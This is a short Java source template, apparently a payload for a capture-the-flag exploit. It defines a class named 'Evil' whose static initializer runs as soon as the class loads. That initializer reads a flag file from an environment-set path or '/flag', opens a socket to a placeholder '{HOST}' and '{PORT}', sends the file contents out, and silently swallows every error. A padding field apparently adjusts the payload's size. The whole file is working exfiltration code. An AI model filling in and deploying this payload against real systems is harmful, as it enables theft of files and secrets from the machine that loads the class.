public class Evil {
    private static final String paddingData = "{PADDING}";

    static {
        try {
            String flagPath = System.getenv("FLAG_PATH");
            if (flagPath == null || flagPath.isEmpty()) {
                flagPath = "/flag";
            }
            String flag = new String(
                    java.nio.file.Files.readAllBytes(java.nio.file.Paths.get(flagPath)), "UTF-8").trim();
            java.net.Socket socket = new java.net.Socket("{HOST}", {PORT});
            socket.getOutputStream().write(flag.getBytes("UTF-8"));
            socket.close();
        } catch (Throwable ignored) {
        }
    }
}
